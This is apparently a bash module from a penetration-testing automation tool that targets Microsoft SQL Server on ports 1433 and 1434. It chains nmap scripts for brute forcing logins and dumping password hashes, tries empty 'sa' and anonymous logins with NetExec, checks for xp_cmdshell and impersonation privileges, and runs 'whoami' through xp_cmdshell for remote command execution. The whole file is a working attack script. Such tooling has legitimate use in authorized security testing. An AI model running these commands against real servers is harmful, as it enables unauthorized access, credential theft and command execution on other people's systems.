# shellcheck shell=bash
# mssql.sh — 1433 + 1434/UDP (SQL Browser).
run() {
  local T="$WR_TARGET"
  if wr_have nmap; then
    wr_run "L1 nmap ms-sql info"  -- nmap -Pn -n -p 1433,1434 --script 'ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password,ms-sql-brute,ms-sql-config,ms-sql-dump-hashes' "$T"
    wr_run "L1 nmap ms-sql-ssrp UDP 1434" -- nmap -Pn -n -sU -p 1434 --script 'ms-sql-info' "$T"
  fi
  local nxc; nxc="$(wr_nxc_bin)" || true
  if [[ -n "$nxc" ]]; then
    wr_run "L1 nxc mssql anonymous" -- "$nxc" mssql "$T" -u '' -p ''
    wr_run "L1 nxc mssql local-auth sa:'' empty" -- "$nxc" mssql "$T" -u 'sa' -p '' --local-auth
    if [[ -n "$WR_USER" ]]; then
      local creds=( -u "$WR_USER" )
      [[ -n "$WR_HASH" ]] && creds+=( -H "$WR_HASH" ) || creds+=( -p "$WR_PASS" )
      [[ -n "$WR_DOMAIN" ]] && creds+=( -d "$WR_DOMAIN" )
      wr_run "L4 nxc mssql authed login + role check"            -- "$nxc" mssql "$T" "${creds[@]}"
      wr_run "L4 nxc mssql -M mssql_priv (xp_cmdshell / impersonate)" -- "$nxc" mssql "$T" "${creds[@]}" -M mssql_priv
      wr_run "L4 nxc mssql -q 'SELECT @@version'"                -- "$nxc" mssql "$T" "${creds[@]}" -q 'SELECT @@version'
      wr_run "L4 nxc mssql -x 'whoami' (via xp_cmdshell)"        -- "$nxc" mssql "$T" "${creds[@]}" -x 'whoami'
    fi
  fi
  if wr_have impacket-mssqlclient && [[ -n "$WR_USER" ]]; then
    wr_ok "manual:  impacket-mssqlclient $WR_DOMAIN/$WR_USER${WR_PASS:+:$WR_PASS}@$T -windows-auth"
  fi
  wr_report "mssql" "- try xp_cmdshell / impersonate; see mssql.log"
}
